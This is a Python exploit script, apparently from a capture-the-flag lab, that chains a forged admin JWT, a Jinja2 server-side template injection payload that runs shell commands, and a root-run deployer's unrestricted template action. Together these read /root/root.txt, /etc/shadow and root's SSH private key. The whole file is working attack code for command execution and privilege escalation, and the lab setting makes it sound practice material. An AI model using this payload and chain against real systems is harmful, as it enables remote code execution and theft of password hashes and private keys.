#!/usr/bin/env python3
"""Flag-2 chain v6: the `template` action's SRC is not restricted. ink-deployer
(root) reads src as a Go text/template and writes the rendered result to dest
(within /opt/inkdrop, which I can read). A flag has no {{ }} so it renders
verbatim => arbitrary root file read. Target /root/root.txt."""
import json, time, base64, importlib.util
spec = importlib.util.spec_from_file_location("mfetch", "mfetch.py")
mf = importlib.util.module_from_spec(spec); spec.loader.exec_module(mf)
H = "app.journal.secdojo"; FORGED = open("forged_admin.jwt").read().strip()

def ssti(cmd):
    body = json.dumps({"template": "{{ cycler.__init__.__globals__.os.popen(c).read() }}", "context": {"c": cmd}})
    _, b = mf.http("POST", "/admin/template/preview", H,
                   {"Authorization": "Bearer " + FORGED, "Content-Type": "application/json"}, body)
    try: return json.loads(b).get("rendered", b.decode("latin1"))
    except Exception: return b.decode("latin1")

D = "/opt/inkdrop/deploy"
targets = {"root": "/root/root.txt", "shadow": "/etc/shadow", "rootssh": "/root/.ssh/id_rsa"}
def man(name, src):
    y = f'name: "t_{name}"\nversion: "1.0.0"\nactions:\n  - type: template\n    src: {json.dumps(src)}\n    dest: {json.dumps(D+"/out_"+name)}\n    vars: {{}}\n'
    return base64.b64encode(y.encode()).decode()

print("[*] queue template-read manifests")
for n, src in targets.items():
    ssti(f"echo {man(n,src)} | base64 -d > {D}/queue/t_{n}.yaml")
print(ssti(f"ls {D}/queue"))

flag = None
for i in range(13):
    time.sleep(10)
    out = ssti(f"for f in {D}/out_*; do echo \"## $f\"; cat \"$f\" 2>/dev/null; done 2>/dev/null")
    if out.strip() and "##" in out:
        print(f"  t+{(i+1)*10}s:\n{out.strip()[:500]}")
    else:
        print(f"  t+{(i+1)*10}s: nothing yet")
    if "flag_" in out:
        flag = out; break
    if i == 8:
        print("   log:", ssti("tail -6 /var/log/ink-deployer.log 2>&1").strip())

print("\n===== RESULT =====")
if flag:
    print(flag.strip())
else:
    print(ssti(f"ls -la {D}/out_* 2>&1; echo ==LOG; tail -8 /var/log/ink-deployer.log 2>&1"))
